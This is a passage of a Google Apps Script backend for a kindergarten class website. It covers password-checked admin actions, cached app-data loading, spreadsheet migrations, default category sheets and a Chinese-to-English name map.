      result = recountAlbum(postData.albumId || postData.id, postData.password);
    } else if (action === 'initAlbumUpload') {
      result = initAlbumUpload(postData, postData.password);
    } else if (action === 'uploadPhotosChunk') {
      result = uploadPhotosChunk(postData, postData.password);
    } else if (action === 'uploadPhotosToAlbum') {
      result = uploadPhotosToAlbum(postData, postData.password);
    } else if (action === 'saveAlbum') {
      result = saveAlbum(postData.albumData || postData.data || postData.album, postData.password);
    } else if (action === 'deleteAlbum') {
      result = deleteAlbum(postData.id || postData.albumId, postData.password);
    } else if (action === 'uploadDocument') {
      result = uploadDocument(postData.meta, postData.file, postData.password);
    } else if (action === 'uploadDocFile') {
      result = uploadDocFile(postData.file, postData.password);
    } else if (action === 'uploadSpotlightImage') {
      result = uploadSpotlightImage(postData.file, postData.password);
    } else if (action === 'getActivityImages') {
      result = getActivityImages(postData.password);
    } else if (action === 'saveDoc') {
      result = saveDoc(postData.docData || postData.data, postData.password);
    } else if (action === 'deleteDoc') {
      result = deleteDoc(postData.id || postData.docId, postData.password);
    } else if (action === 'updateSettings') {
      result = updateSettings(postData.settings, postData.password);
    } else if (action === 'uploadSong') {
      result = uploadSong(postData.meta, postData.file, postData.password);
    } else if (action === 'saveSong') {
      result = saveSong(postData.songData || postData.data, postData.password);
    } else if (action === 'deleteSong') {
      result = deleteSong(postData.id || postData.songId, postData.password);
    } else if (action === 'adminSongList') {
      result = adminSongList(postData.password);
    } else if (action === 'adminSongSetAccess') {
      result = adminSongSetAccess(postData.ids, postData.blocked, postData.password);
    } else if (action === 'batchUpdateSongDurations') {
      result = checkPassword(postData.password)
        ? batchUpdateSongDurations_(postData.durationsMap || postData.data || {})
        : authFail_();
    } else if (action === 'mapList') {
      result = adminMapList(postData.kind, postData.password);
    } else if (action === 'mapSave') {
      result = adminMapSave(postData.kind, postData.changes, postData.password);
    } else if (action === 'mapDelete') {
      result = adminMapDelete(postData.kind, postData.zhList, postData.password);
    } else if (action === 'mapSync') {
      result = adminMapSync(postData.kind, postData.password);
    } else if (action === 'textDraft') {
      result = adminTextDraft(postData.limit, postData.password);
    } else if (action === 'textAdopt') {
      result = adminTextAdopt(postData.zhList, postData.password);
    } else if (action === 'mapDraft') {
      result = adminMapDraft(postData.kind, postData.limit, postData.password);
    } else if (action === 'mapAdopt') {
      result = adminMapAdopt(postData.kind, postData.zhList, postData.password);
    } else if (action === 'mapStatus') {
      result = adminMapStatus(postData.password);
    } else if (action === 'saveTheme') {
      result = saveTheme(postData.themeData || postData.data, postData.password);
    } else if (action === 'deleteTheme') {
      result = deleteTheme(postData.id || postData.themeId, postData.password);
    } else if (action === 'saveSemesterTask') {
      result = saveSemesterTask(postData.data || postData.taskData, postData.password);
    } else if (action === 'deleteSemesterTask') {
      result = deleteSemesterTask(postData.id || postData.taskId, postData.password);
    } else if (action === 'copySemesterTasks') {
      result = copySemesterTasks(postData.fromSemester, postData.toSemester, postData.password);
    } else if (action === 'saveTaskOverview') {
      result = saveTaskOverview(postData.semester, postData.link, postData.password);
    } else if (action === 'saveTransitionItem') {
      result = saveTransitionItem(postData.data, postData.password);
    } else if (action === 'deleteTransitionItem') {
      result = deleteTransitionItem(postData.id, postData.password);
    } else if (action === 'copyTransitionYear') {
      result = copyTransitionYear(postData.fromYear, postData.toYear, postData.password);
    } else if (action === 'saveTransitionArticle') {
      result = saveTransitionArticle(postData.data, postData.password);
    } else if (action === 'deleteTransitionArticle') {
      result = deleteTransitionArticle(postData.id, postData.password);
    } else if (action === 'saveMobileNav') {
      result = saveMobileNav(postData.tabs, postData.password);
    } else if (action === 'saveSiteTitles') {
      result = saveSiteTitles(postData.titles, postData.password);
    }

    // 只記錄「成功」的結果（失敗的操作重試時仍應重新執行）；保留 10 分鐘，涵蓋逾時重送與上傳區塊重試
    if (idemKey && !dupResult && result && result.success === true) {
      try {
        const js = JSON.stringify(result);
        if (js.length <= 90000) CacheService.getScriptCache().put('idem_' + idemKey, js, 600);
      } catch (cacheErr) {}
    }

    if (postData && postData.requestId) {
      result.requestId = postData.requestId;
    }

    // 若為 form 模式（來自 GitHub Pages iframe），回傳帶有 postMessage 的 HTML 頁面
    if (isFormMode) return formModeResponse_(result, postData.origin);

    return ContentService.createTextOutput(JSON.stringify(result))
      .setMimeType(ContentService.MimeType.JSON);
  } catch (err) {
    const errObj = { success: false, error: err.toString() };
    if (postData && postData.requestId) errObj.requestId = postData.requestId;
    if (isFormMode) return formModeResponse_(errObj, postData && postData.origin);
    return ContentService.createTextOutput(JSON.stringify(errObj))
      .setMimeType(ContentService.MimeType.JSON);
  } finally {
    if (lock) {
      try { lock.releaseLock(); } catch (releaseErr) {}
    }
  }
}

/**
 * 取得試算表實例
 */
function getSpreadsheet_() {
  try {
    if (SPREADSHEET_ID) {
      return SpreadsheetApp.openById(SPREADSHEET_ID);
    }
  } catch (e) {
    console.warn('Cannot open by SPREADSHEET_ID, falling back to active spreadsheet: ' + e);
  }
  return SpreadsheetApp.getActiveSpreadsheet();
}

/**
 * 清除 getAppData 雲端快取，確保寫入時立即生效
 */
function clearAppDataCache_() {
  try {
    const cache = CacheService.getScriptCache();
    cache.remove('app_data_v3');
    cache.remove('app_data_v4');
    cacheRemoveLarge_('text_map_v1'); // 英文對照快取
    // 相簿照片清單快取也一併清除（上傳／刪除相片、手動「清除快取」後立即生效）
    const keysJson = cache.get('albph_keys');
    if (keysJson) {
      cache.removeAll(JSON.parse(keysJson).map(function(id) { return 'albph_' + id; }));
      cache.remove('albph_keys');
    }
  } catch (e) {}
}

/**
 * 取得前台初始化所需的全部資料（一次取得，加速前端渲染）
 */
let APP_DATA_FORCE_REFRESH_ = false; // 僅預熱觸發器在自己的執行內設為 true（每次執行各有獨立的全域變數，不影響網頁請求）
const APP_DATA_CACHE_TTL_SEC = 600;     // 快取 10 分鐘；預熱觸發器每 5 分鐘重建一次，所以使用者幾乎都命中快取
const APP_DATA_CACHE_KEY = 'app_data_v4';
const APP_DATA_GZ_PREFIX = 'gz1:';      // 壓縮格式的前綴（gzip 後再 base64）；沒有這個前綴的是舊的純 JSON，仍可讀
const APP_DATA_CACHE_MAX_BYTES = 90000; // CacheService 單筆上限 100KB（位元組），留 10% 餘裕；壓縮後仍超過就不快取（照常回傳，只是每次重建）

function utf8Length_(s) {
  let n = 0;
  for (let i = 0; i < s.length; i++) {
    const c = s.charCodeAt(i);
    if (c < 0x80) n += 1;
    else if (c < 0x800) n += 2;
    else if (c >= 0xD800 && c <= 0xDBFF) { n += 4; i++; }
    else n += 3;
  }
  return n;
}

/**
 * 把 getAppData 的結果存進快取：先 gzip＋base64（實測 85.7KB → 約 35KB，空間約 2.9 倍）。
 * 沒有壓縮功能或壓縮失敗就存純 JSON；超過上限就不存（並清掉舊的）。快取只是加速，任何失敗都不能影響回應。回傳是否有存進去。
 */
function appDataCachePut_(result) {
  try {
    const cache = CacheService.getScriptCache();
    const json = JSON.stringify(result);
    let packed = json;
    try {
      if (typeof Utilities.gzip === 'function') {
        const gz = Utilities.gzip(Utilities.newBlob(json, 'application/json', 'app_data.json'));
        packed = APP_DATA_GZ_PREFIX + Utilities.base64Encode(gz.getBytes());
      }
    } catch (e) { packed = json; }
    if (utf8Length_(packed) > APP_DATA_CACHE_MAX_BYTES) {
      cache.remove(APP_DATA_CACHE_KEY);
      console.warn('getAppData 快取：壓縮後仍超過 ' + APP_DATA_CACHE_MAX_BYTES + ' 位元組，不快取（目前 ' + utf8Length_(packed) + '）');
      return false;
    }
    cache.put(APP_DATA_CACHE_KEY, packed, APP_DATA_CACHE_TTL_SEC);
    return true;
  } catch (e) {
    return false;
  }
}

/** 讀出 getAppData 的快取（壓縮或舊的純 JSON 都認得）；沒有、壞掉、解不開一律回傳 null（呼叫端會重建）。 */
function appDataCacheGet_() {
  try {
    const s = CacheService.getScriptCache().get(APP_DATA_CACHE_KEY);
    if (!s) return null;
    if (s.indexOf(APP_DATA_GZ_PREFIX) === 0) {
      const bytes = Utilities.base64Decode(s.slice(APP_DATA_GZ_PREFIX.length));
      const json = Utilities.ungzip(Utilities.newBlob(bytes, 'application/x-gzip', 'app_data.gz')).getDataAsString('UTF-8');
      return JSON.parse(json);
    }
    return JSON.parse(s);
  } catch (e) {
    return null;
  }
}

/**
 * 公開資料的活動：Events 工作表同時有 calendarPrompt 與「行事曆提示」兩欄，內容相同，公開資料只留 calendarPrompt。
 * calendarPrompt 空白時由舊欄位補上（只填舊欄位的活動不會遺失提示）。前台本來就是 calendarPrompt 優先、舊欄位備援。
 */
function eventsPublicView_(events) {
  return (events || []).map(function(ev) {
    if (!ev || !Object.prototype.hasOwnProperty.call(ev, '行事曆提示')) return ev;
    const out = {};
    Object.keys(ev).forEach(function(k) { if (k !== '行事曆提示') out[k] = ev[k]; });
    if (!String(out.calendarPrompt || '').trim() && String(ev['行事曆提示'] || '').trim()) out.calendarPrompt = ev['行事曆提示'];
    return out;
  });
}

function getAppData() {
  try {
    // 1. 優先嘗試讀取快取（大幅降低延遲至 0.2s，避免前端久候）
    try {
      if (!APP_DATA_FORCE_REFRESH_) {
        const cached = appDataCacheGet_();
        if (cached) return cached;
      }
    } catch (e) {}

    const ss = getSpreadsheet_();
    if (!ss) throw new Error('無法開啟 Google 試算表');

    ensureDatabaseInitialized_();

    // 自動移轉 Events 欄位：將 category 改為 categoryMajor，並在右側插入 categoryMinor
    let evtSheet = ss.getSheetByName('Events');
    if (evtSheet) {
      let headers = evtSheet.getDataRange().getValues()[0] || [];
      let catIndex = headers.indexOf('category');
      let catMajorIndex = headers.indexOf('categoryMajor');
      let catMinorIndex = headers.indexOf('categoryMinor');
      
      if (catIndex > -1 && catMajorIndex === -1) {
        // 把原本的 category 改名為 categoryMajor
        evtSheet.getRange(1, catIndex + 1).setValue('categoryMajor');
        
        // 如果沒有 categoryMinor，就插在 categoryMajor 旁邊
        if (catMinorIndex === -1) {
          evtSheet.insertColumnAfter(catIndex + 1);
          evtSheet.getRange(1, catIndex + 2).setValue('categoryMinor');
        }
      }

      // 檢查並自動修復曾因舊版程式欄位位移的 EV-14
      let allEvtValues = evtSheet.getDataRange().getValues();
      if (allEvtValues.length > 1) {
        let curHeaders = allEvtValues[0].map(h => String(h).trim());
        let idCol = curHeaders.indexOf('id');
        let catMajCol = curHeaders.indexOf('categoryMajor');
        let catMinCol = curHeaders.indexOf('categoryMinor');
        let timeCol = curHeaders.indexOf('timeLocation');
        let descCol = curHeaders.indexOf('description');
        if (idCol > -1 && catMinCol > -1 && timeCol > -1) {
          for (let r = 1; r < allEvtValues.length; r++) {
            if (String(allEvtValues[r][idCol]) === 'EV-14') {
              let minVal = String(allEvtValues[r][catMinCol]);
              if (minVal.includes(':') || minVal.includes('10:00')) {
                evtSheet.getRange(r + 1, catMajCol + 1).setValue('班級主題');
                evtSheet.getRange(r + 1, catMinCol + 1).setValue('幸福廚房');
                evtSheet.getRange(r + 1, timeCol + 1).setValue('10:00 至 12:20');
                evtSheet.getRange(r + 1, descCol + 1).setValue('🌟 諾 A 班十月份幸福廚房手作日！');
              }
            }
          }
        }
      }

      // 自動移轉：檢查是否有 calendarPrompt 或 行事曆提示 欄位，若無則自動在 categoryMinor 後（或最後一欄）加入
      let curHeadersForPrompt = evtSheet.getDataRange().getValues()[0].map(h => String(h).trim());
      let promptCol = curHeadersForPrompt.indexOf('calendarPrompt');
      let cnPromptCol = curHeadersForPrompt.indexOf('行事曆提示');
      if (promptCol === -1 && cnPromptCol === -1) {
        let catMinCol = curHeadersForPrompt.indexOf('categoryMinor');
        if (catMinCol > -1) {
          evtSheet.insertColumnAfter(catMinCol + 1);
          evtSheet.getRange(1, catMinCol + 2).setValue('calendarPrompt');
        } else {
          evtSheet.getRange(1, curHeadersForPrompt.length + 1).setValue('calendarPrompt');
        }
      }

      // 確保 EV-17 塗氟活動若尚未設定行事曆提示，自動設定 '牙齒塗氟'
      let refreshedEvtValues = evtSheet.getDataRange().getValues();
      if (refreshedEvtValues.length > 1) {
        let latestHeaders = refreshedEvtValues[0].map(h => String(h).trim());
        let idCol = latestHeaders.indexOf('id');
        let promptColIdx = latestHeaders.indexOf('calendarPrompt');
        if (promptColIdx === -1) promptColIdx = latestHeaders.indexOf('行事曆提示');
        if (idCol > -1 && promptColIdx > -1) {
          for (let r = 1; r < refreshedEvtValues.length; r++) {
            if (String(refreshedEvtValues[r][idCol]) === 'EV-17') {
              let curPrompt = String(refreshedEvtValues[r][promptColIdx] || '').trim();
              if (!curPrompt) {
                evtSheet.getRange(r + 1, promptColIdx + 1).setValue('牙齒塗氟');
              }
            }
          }
        }
      }
    }

    const events = eventsPublicView_(getSheetDataAsObjects_(ss.getSheetByName('Events')));
    // 特殊活動章（遊戲化第二階段）：stamp 欄 Y＝家長在活動期間打開網站可以拿到這個活動的圖章；只有勾選的活動才帶 stamp: true，其餘不放（資料不變大）
    events.forEach(function(e) { if (eventStamp_(e.stamp)) e.stamp = true; else delete e.stamp; });
    const menus = getSheetDataAsObjects_(ss.getSheetByName('Menus'));
    const spotlights = getSheetDataAsObjects_(ss.getSheetByName('Spotlight'));
    const docs = getSheetDataAsObjects_(ss.getSheetByName('Docs'));
    // 自動補足或推導常用文件的副檔名 (PDF, DOCX, XLSX, PPTX 等)
    docs.forEach(function(doc) {
      if (!doc.fileExtension) {
        let ext = '';
        const m = String(doc.fileName || '').match(/\.([a-zA-Z0-9]+)$/);
        if (m) {
          ext = m[1].toLowerCase();
        } else if (doc.driveFileId) {
          try {
            const df = DriveApp.getFileById(doc.driveFileId);
            const rName = df.getName();
            const rm = String(rName || '').match(/\.([a-zA-Z0-9]+)$/);
            if (rm) ext = rm[1].toLowerCase();
            else {
              const mime = df.getMimeType();
              if (mime.indexOf('pdf') !== -1) ext = 'pdf';
              else if (mime.indexOf('word') !== -1 || mime.indexOf('document') !== -1) ext = 'docx';
              else if (mime.indexOf('sheet') !== -1 || mime.indexOf('excel') !== -1 || mime.indexOf('spreadsheet') !== -1) ext = 'xlsx';
              else if (mime.indexOf('presentation') !== -1 || mime.indexOf('powerpoint') !== -1) ext = 'pptx';
            }
          } catch (e) {}
        }
        doc.fileExtension = ext || 'pdf';
      }
    });
    // 一份文件多個檔案：files 欄（JSON）解析成陣列；沒有就是空陣列（舊式單檔文件）
    docs.forEach(function(d) { d.files = parseDocFiles_(d.files); });
    docs.forEach(function(d) { d.pinned = docPinned_(d.pinned); });
    const settings = getSettingsObject_(ss.getSheetByName('Settings'));

    // 確保 DocCategories 工作表存在
    let docCatSheet = ss.getSheetByName('DocCategories');
    if (!docCatSheet) {
      docCatSheet = ss.insertSheet('DocCategories');
      docCatSheet.appendRow(['categoryName']);
      docCatSheet.getRange(1, 1, 1, 1).setFontWeight('bold').setBackground('#E0E7FF');
      const defaultCats = [
        ['全部文件'],
        ['保健用藥'],
        ['學期行事曆'],
        ['餐飲菜單'],
        ['親師手冊']
      ];
      docCatSheet.getRange(2, 1, defaultCats.length, 1).setValues(defaultCats);
    }
    const docCategories = getSheetDataAsObjects_(docCatSheet).map(row => row.categoryName).filter(Boolean);

    // 確保 EventTargets 工作表存在
    let evTargetSheet = ss.getSheetByName('EventTargets');
    if (!evTargetSheet) {
      evTargetSheet = ss.insertSheet('EventTargets');
      evTargetSheet.appendRow(['targetName', 'displayName']);
      evTargetSheet.getRange(1, 1, 1, 2).setFontWeight('bold').setBackground('#E0E7FF');
      const defaultTargets = [
        ['全園活動', '🏫 全園活動'],
        ['全園適用', '🏫 全園適用'],
        ['親職活動', '👨‍👩‍👧 親職活動'],
        ['親師座談', '👨‍👩‍👧 親師座談'],
        ['諾貝爾 A ', '❤️ 諾貝爾 A'],
        ['諾貝爾 B', '💛 諾貝爾 B'],
        ['諾貝爾 C', '💛 諾貝爾 C'],
        ['諾奧', '💛 諾奧'],
        ['奧斯卡', '💛 奧斯卡'],
        ['雨奧', '💛 雨奧'],
        ['米羅 A', '💛 米羅 A'],
        ['米羅 B', '💛 米羅 B'],
        ['雨果', '💛 雨果']
      ];
      evTargetSheet.getRange(2, 1, defaultTargets.length, 2).setValues(defaultTargets);
    }
    const eventTargets = getSheetDataAsObjects_(evTargetSheet).filter(row => row.targetName);

    // 確保 EventCategories 工作表存在 (大項)
    let evCatSheet = ss.getSheetByName('EventCategories');
    if (!evCatSheet) {
      evCatSheet = ss.insertSheet('EventCategories');
      evCatSheet.appendRow(['categoryName']);
      evCatSheet.getRange(1, 1, 1, 1).setFontWeight('bold').setBackground('#E0E7FF');
      const defaultCats = [
        ['重要活動'],
        ['班級主題'],
        ['親職講座'],
        ['全園活動'],
        ['節慶放假'],
        ['園務消毒']
      ];
      evCatSheet.getRange(2, 1, defaultCats.length, 1).setValues(defaultCats);
    }
    let eventCategoriesMajor = getSheetDataAsObjects_(evCatSheet).map(row => row.categoryName).filter(Boolean);
    
    // 確保 EventCategoriesMinor 工作表存在 (細項)
    let evCatMinorSheet = ss.getSheetByName('EventCategoriesMinor');
    if (!evCatMinorSheet) {
      evCatMinorSheet = ss.insertSheet('EventCategoriesMinor');
      evCatMinorSheet.appendRow(['categoryName']);
      evCatMinorSheet.getRange(1, 1, 1, 1).setFontWeight('bold').setBackground('#E0E7FF');
      const defaultCatsMinor = [
        ['幸福廚房'],
        ['慶生活動'],
        ['戶外踏訪'],
        ['高峰活動'],
        ['歲末活動']
      ];
      evCatMinorSheet.getRange(2, 1, defaultCatsMinor.length, 1).setValues(defaultCatsMinor);
    }
    let eventCategoriesMinor = getSheetDataAsObjects_(evCatMinorSheet).map(row => row.categoryName).filter(Boolean);

    // 自動補齊與去重大項與細項，包含既有活動曾出現之項目（如「親職活動」），防止前端下拉選單遺漏
    const majorSet = new Set(eventCategoriesMajor.map(c => String(c).trim()).filter(Boolean));
    ['重要活動', '班級主題', '全園活動', '休園'].forEach(c => majorSet.add(c));
    const minorSet = new Set(eventCategoriesMinor.map(c => String(c).trim()).filter(Boolean));
    ['幸福廚房', '親職講座', '親師座談', '親職活動', '慶生活動', '戶外踏訪', '高峰活動', '歲末活動', '闖關活動', '節慶放假', '園務消毒', '開學活動', '健康檢查'].forEach(c => minorSet.add(c));
    (events || []).forEach(e => {
      if (e.categoryMajor) majorSet.add(String(e.categoryMajor).trim());
      if (e.categoryMinor) minorSet.add(String(e.categoryMinor).trim());
    });
    eventCategoriesMajor = Array.from(majorSet);
    eventCategoriesMinor = Array.from(minorSet);

    // 確保 AlbumCategories 工作表存在（相簿活動類別，可於 Google Sheets 自行編輯）
    let albumCatSheet = ss.getSheetByName('AlbumCategories');
    if (!albumCatSheet) {
      albumCatSheet = ss.insertSheet('AlbumCategories');
      albumCatSheet.appendRow(['categoryName']);
      albumCatSheet.getRange(1, 1, 1, 1).setFontWeight('bold').setBackground('#CCFBF1');
      const defaultAlbumCats = [
        ['班級主題'],
        ['全園活動'],
        ['親職活動'],
        ['節慶活動'],
        ['幸福廚房'],
        ['健康檢查'],
        ['戶外踏訪'],
        ['日常生活']
      ];
      albumCatSheet.getRange(2, 1, defaultAlbumCats.length, 1).setValues(defaultAlbumCats);
    }
    let albumCategories = getSheetDataAsObjects_(albumCatSheet).map(row => row.categoryName).filter(Boolean);
    if (!albumCategories || albumCategories.length === 0) {
      albumCategories = ['班級主題', '全園活動', '親職活動', '節慶活動', '幸福廚房', '健康檢查', '戶外踏訪', '日常生活'];
    }

    // 確保 Albums 工作表存在（相簿資料庫紀錄）
    let albumsSheet = ss.getSheetByName('Albums');
    if (!albumsSheet) {
      albumsSheet = ss.insertSheet('Albums');
      albumsSheet.appendRow(['id', 'category', 'title', 'folderName', 'photoCount', 'coverUrl', 'folderUrl', 'updatedAt']);
      albumsSheet.getRange(1, 1, 1, 8).setFontWeight('bold').setBackground('#CCFBF1');
    }

    let actFolderUrl = '';
    let actFolderId = '';
    try {
      const actFolder = getActivityFolder_();
      if (actFolder) {
        actFolderUrl = actFolder.getUrl();
        actFolderId = actFolder.getId();
      }
    } catch (e) {
      console.warn('Get activity folder for getAppData failed: ' + e);
    }

    let albumList = [];
    try {
      const albRes = getAlbums();
      if (albRes && albRes.albums) albumList = albRes.albums;
    } catch (e) {
      console.warn('getAlbums inside getAppData failed: ' + e);
    }

    // 確保 Songs / SongCategories 工作表存在（唱跳音符），並讀出資料
    let songList = [];
    let songCategories = [];
    try {
      let songData = getSongsData_();
      songList = songData.songs;
      songCategories = songData.categories;

      // 自動檢查修復：若有歌曲時長為空、為 1、為 00:01，自動觸發從 YouTube 抓取真實時長
      let hasInvalidDuration = false;
      if (songList && songList.length > 0) {
        for (let i = 0; i < songList.length; i++) {
          const d = String(songList[i].duration || '').trim();
          if (!d || d === '1' || d === '00:01' || d === '0:01' || d === '00:00') {
            hasInvalidDuration = true;
            break;
          }
        }
      }
      if (hasInvalidDuration) {
        const syncRes = syncAllSongDurations_(false);
        if (syncRes && syncRes.updatedCount > 0) {
          songData = getSongsData_();
          songList = songData.songs;
          songCategories = songData.categories;
        }
      }
    } catch (e) {
      console.warn('getSongsData inside getAppData failed: ' + e);
    }

    // 確保 Themes / ThemeSemesters 工作表存在（主題活動），並讀出資料
    let themeList = [];
    let themeSemesters = [];
    let themeOverviews = {};
    try {
      const themeData = getThemesData_();
      themeList = themeData.themes;
      themeSemesters = themeData.semesters;
      themeOverviews = themeData.overviews || {};
    } catch (e) {
      console.warn('getThemesData inside getAppData failed: ' + e);
    }

    // 學期任務（班級小任務、家長配合事項）與各學期的選填總覽圖
    let semesterTasks = [];
    let taskOverviews = {};
    try {
      const taskData = getSemesterTasksData_();
      semesterTasks = taskData.tasks;
      taskOverviews = taskData.overviews;
    } catch (e) {
      console.warn('getSemesterTasksData_ inside getAppData failed: ' + e);
    }

    // 幼小銜接（銜接計畫項目、銜接文章）
    let transitionPlan = [];
    let transitionArticles = [];
    try {
      const trData = getTransitionData_();
      transitionPlan = trData.plan;
      transitionArticles = trData.articles;
    } catch (e) {
      console.warn('getTransitionData_ inside getAppData failed: ' + e);
    }

    const result = {
      success: true,
      data: {
        events: events || [],
        menus: menus || [],
        spotlights: spotlights || [],
        docs: docs || [],
        docCategories: docCategories || [],
        albumCategories: albumCategories || [],
        albums: albumList || [],
        songs: songList.map(songPublicView_),
        songCategories: songCategories,
        themes: themeList,
        themeSemesters: themeSemesters,
        themeOverviews: themeOverviews,
        semesterTasks: semesterTasks,
        taskOverviews: taskOverviews,
        transitionPlan: transitionPlan,
        transitionArticles: transitionArticles,
        eventTargets: eventTargets || [],
        eventCategoriesMajor: eventCategoriesMajor || [],
        eventCategoriesMinor: eventCategoriesMinor || [],
        nameMap: getNameMapForApp_(ss),
        settings: {
          className: settings.CLASS_NAME || '諾貝爾 A 班',
          kindergartenName: settings.KINDERGARTEN_NAME || '桃子腳幼兒園',
          albumsFolderId: settings.ALBUMS_FOLDER_ID || ALBUMS_FOLDER_ID,
          docsFolderId: settings.DOCS_FOLDER_ID || DOCS_FOLDER_ID,
          activityFolderId: actFolderId || settings.ACTIVITY_FOLDER_ID || '',
          activityFolderUrl: actFolderUrl || ('https://drive.google.com/drive/folders/' + (actFolderId || ALBUMS_FOLDER_ID)),
          mobileNavTabs: parseMobileNavTabs_(settings.MOBILE_NAV_TABS),
          tickerMessage: settings.TICKER_MESSAGE || '歡迎光臨諾貝爾 A 班！請隨時關注今日活動與營養美味菜單～',
          // 介面標題（頁首、頁尾）：空字串＝前台用內建預設文字
          ...siteTitlesFromSettings_(settings)
        }
      }
    };
    appDataCachePut_(result);
    return result;
  } catch (err) {
    return {
      success: false,
      error: err.toString()
    };
  }
}

// -------------------------------------------------------------
// 名稱對照表（NameMap）：試算表維護的名稱（類別、學期、活動對象）的英文對照
// -------------------------------------------------------------
const NAME_MAP_SHEET = 'NameMap';
const NAME_MAP_HEADERS = ['zh', 'en', 'draft', 'used_in', 'note'];   // draft＝機器翻譯草稿（不公開，核對後才採用為 en）；舊工作表會自動補上這欄
const NAME_MAP_MAX_LEN = 100;       // 單一英文名稱的長度上限
const NAME_MAP_MAX_ENTRIES = 500;   // 回傳給前台的對照筆數上限
const NAME_MAP_SKIP = { '全部文件': 1, '全部': 1 };   // 前台以固定文字（語系字典）呈現，不查對照表

// 字典工作表：[工作表, 欄位名稱, 顯示用名稱]
const NAME_DICTIONARIES_ = [
  ['AlbumCategories', 'categoryName', '相簿類別'],
  ['DocCategories', 'categoryName', '文件類別'],
  ['SongCategories', 'categoryName', '歌曲類別'],
  ['ThemeSemesters', 'semesterName', '學期'],
  ['EventCategories', 'categoryName', '活動大項（目前前台未顯示）'],
  ['EventCategoriesMinor', 'categoryName', '活動細項（目前前台未顯示）'],
  ['EventTargets', 'targetName', '活動對象']
];
// 資料表中「使用到這些名稱」的欄位：[工作表, 欄位, 以逗號分隔?, 對應的字典名稱]
const NAME_USAGES_ = [
  ['Events', 'target', true, '活動對象'],
  ['Events', 'categoryMajor', false, '活動大項（目前前台未顯示）'],
  ['Events', 'categoryMinor', false, '活動細項（目前前台未顯示）'],
  ['Albums', 'category', false, '相簿類別'],
  ['Docs', 'category', false, '文件類別'],
  ['Songs', 'category', false, '歌曲類別'],
  ['Themes', 'semester', false, '學期'],
  ['SemesterTasks', 'semester', false, '學期']
];
// 程式內建、不在任何字典裡但前台會顯示的名稱
const NAME_BUILTINS_ = [['全園', '程式內建（活動對象留白時的預設名稱）']];

// 英文草稿：只在「新增列」時預填；已存在的列永遠不覆蓋（老師改過的英文不會被洗掉）。
// 班級名稱等專有名詞刻意不給草稿（留空，前台暫時顯示中文）。
const NAME_DRAFTS_ = {
  '主題活動': 'Theme Activities', '生活日常': 'Daily Life', '學習區': 'Learning Centers', '大肌肉活動': 'Gross Motor Activities',
  '幸福廚房': 'Happy Kitchen', '慶生會': 'Birthday Party', '戶外踏訪': 'Outdoor Excursions', '節慶活動': 'Festival Activities',
  '保健用藥': 'Health & Medication', '餐飲菜單': 'Meal Menus', '親師手冊': 'Parent-Teacher Handbook', '學期行事曆': 'Semester Calendar',
  '重要活動': 'Important Events', '班級主題': 'Class Themes', '全園活動': 'School-wide Events', '休園': 'School Closed',
  '親職講座': 'Parent Workshop', '親師座談': 'Parent-Teacher Meeting', '慶生活動': 'Birthday Celebration', '歲末活動': 'Year-end Event',
  '闖關活動': 'Challenge Stations', '節慶放假': 'Holiday Break', '園務消毒': 'Campus Disinfection', '開學活動': 'Back-to-school Event',
  '健康檢查': 'Health Check-up', '親職活動': 'Parent Event', '全園適用': 'All Classes', '全園': 'School-wide'
};

function normalizeName_(s) {
  return String(s === undefined || s === null ? '' : s).replace(/[\s　]+/g, ' ').trim();
}
function hasCjk_(s) { return /[㐀-鿿]/.test(s); }

function draftNameTranslation_(zh) {
  const n = normalizeName_(zh);
  if (Object.prototype.hasOwnProperty.call(NAME_DRAFTS_, n)) return NAME_DRAFTS_[n];
  const m = n.match(/^(\d+)\s*學年\s*([上下])學期$/);
  if (m) return 'Academic Year ' + m[1] + ', Semester ' + (m[2] === '上' ? 1 : 2);
  return '';
}

function readSheetRows_(ss, sheetName) {
  const sh = ss.getSheetByName(sheetName);
  if (!sh) return { headers: [], rows: [] };
  const values = sh.getDataRange().getValues();
  if (values.length === 0) return { headers: [], rows: [] };
  return { headers: values[0].map(function(h) { return String(h).trim(); }), rows: values.slice(1) };
}

/**
 * 掃描所有字典與資料列，找出「前台會顯示的、含中文」的名稱。
 * 回傳 { names: { 正規化名稱: { labels:[...], notes:[...] } }, order:[...] }
 */
function collectNameSources_(ss) {
  const names = {};
  const order = [];
  function touch(name, label) {
    if (!names[name]) { names[name] = { labels: [], notes: [] }; order.push(name); }
    if (label && names[name].labels.indexOf(label) === -1) names[name].labels.push(label);
    return names[name];
  }
  const dictSets = {};   // 字典名稱 → 正規化名稱集合
  NAME_DICTIONARIES_.forEach(function(d) {
    const data = readSheetRows_(ss, d[0]);
    const idx = data.headers.indexOf(d[1]);
    dictSets[d[2]] = dictSets[d[2]] || {};
    if (idx === -1) return;
    data.rows.forEach(function(row) {
      const raw = String(row[idx] === undefined || row[idx] === null ? '' : row[idx]);
      const n = normalizeName_(raw);
      if (!n || !hasCjk_(n) || NAME_MAP_SKIP[n]) return;
      const rec = touch(n, d[2]);
      dictSets[d[2]][n] = true;
      if (raw !== n && rec.notes.indexOf('字典「' + d[0] + '」中此名稱前後或中間有多餘空白（系統已自動忽略空白差異，建議到字典修正）') === -1) {
        rec.notes.push('字典「' + d[0] + '」中此名稱前後或中間有多餘空白（系統已自動忽略空白差異，建議到字典修正）');
      }
    });
  });
  NAME_USAGES_.forEach(function(u) {
    const data = readSheetRows_(ss, u[0]);
    const idx = data.headers.indexOf(u[1]);
    if (idx === -1) return;
    data.rows.forEach(function(row) {
      const cell = row[idx];
      if (cell === undefined || cell === null || cell === '') return;
      const parts = u[2] ? String(cell).split(/[,，]/) : [String(cell)];
      parts.forEach(function(part) {
        const n = normalizeName_(part);
        if (!n || !hasCjk_(n) || NAME_MAP_SKIP[n]) return;
        const rec = touch(n, u[3]);
        if (!dictSets[u[3]] || !dictSets[u[3]][n]) {
          const msg = '「' + u[0] + '」資料用了這個名稱，但字典「' + u[3] + '」沒有（可能是打錯字，或字典漏列）';
          if (rec.notes.indexOf(msg) === -1) rec.notes.push(msg);
        }
      });
    });
  });
  NAME_BUILTINS_.forEach(function(b) { const rec = touch(b[0], b[1]); });
  // 介面標題（頁首）：自訂的基金會、學校、班級名稱與標籤（沒自訂＝預設，前台用內建英文，不需要對照）
  siteTitleCustoms_(ss).forEach(function(c) {
    if (c.field.kind !== 'name') return;
    const n = normalizeName_(c.value);
    if (!n || !hasCjk_(n) || NAME_MAP_SKIP[n]) return;
    touch(n, c.field.area + '：' + c.field.label);
  });
  return { names: names, order: order };
}

/** 確保 NameMap 工作表存在並回傳 { sheet, cols }（欄位位置從 1 起算） */
